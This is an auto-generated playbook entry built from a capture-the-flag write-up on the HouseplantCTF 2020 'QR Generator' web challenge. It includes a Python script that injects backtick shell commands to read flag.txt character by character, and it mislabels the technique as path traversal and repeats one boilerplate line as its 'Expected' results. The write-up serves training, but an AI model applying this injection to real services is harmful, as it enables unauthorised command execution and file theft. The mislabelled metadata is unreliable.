# QR Generator

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4C8C5BCE5E8E0005`
> Repository: apoirrier/CTFs-writeups
> Original path: HouseplantCTF2020/Web/QRGenerator.md
> Source: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/HouseplantCTF2020/Web/QRGenerator.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** HouseplantCTF 2020
**Difficulty:** 

## Description

I was playing around with some stuff on my computer and found out that you can generate QR codes! I tried to make an online QR code generator, but it seems that's not working like it should be. Would you mind taking a look? http://challs.houseplant.riceteacatpanda.wtf:30004 Hint! For some reason, my website isn't too fond of backticks...

## Concept

Reproduce the documented solution for QR Generator and recover the flag.

## Objective

Reproduce the documented solution for QR Generator and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 2/2 snippets parsed; none executed.

## Indicators

- Solution
- Solution (command 2)

## Tools

python

## Phases

### exploitation: Solution

When we go to the website, we see a simple input line. When we enter something in it, we get back a QR code. By reading the QR code, we remark that only the first letter is displayed in the QR code. Using the hint, we also see that by giving backticks, we can execute commands. For instance, echo "hello" gives back the QR code displaying h. If an error occurs, we get a QR code displaying error. Trying cat flag.txt does not produce an error and shows r, which is promising as the flag format is rtc

```bash
cat flag.txt | head -c {} | tail -c 1
```

**Expected:** we see a simple input line.

### exploitation: Solution (command 2)

When we go to the website, we see a simple input line. When we enter something in it, we get back a QR code. By reading the QR code, we remark that only the first letter is displayed in the QR code. Using the hint, we also see that by giving backticks, we can execute commands. For instance, echo "hello" gives back the QR code displaying h. If an error occurs, we get a QR code displaying error. Trying cat flag.txt does not produce an error and shows r, which is promising as the flag format is rtc

```python
import requests
from PIL import Image
import zbarlight

for i in range(1,100):
    param = {'text': "`cat flag.txt | head -c {} | tail -c 1`".format(i)}
    r = requests.get("http://challs.houseplant.riceteacatpanda.wtf:30004/qr", params=param)

    with open("qrcode.jpg", "wb") as f:
        f.write(r.content)

    with open("qrcode.jpg", 'rb') as image_file:
        image = Image.open(image_file)
        image.load()

    codes = zbarlight.scan_codes(['qrcode'], image)[0]
    print(codes.decode()[0], end="")
```

**Expected:** we see a simple input line.

## Source

- Repository: `apoirrier/CTFs-writeups`
- Path: `HouseplantCTF2020/Web/QRGenerator.md`
- Commit: `ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc`
- URL: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/HouseplantCTF2020/Web/QRGenerator.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
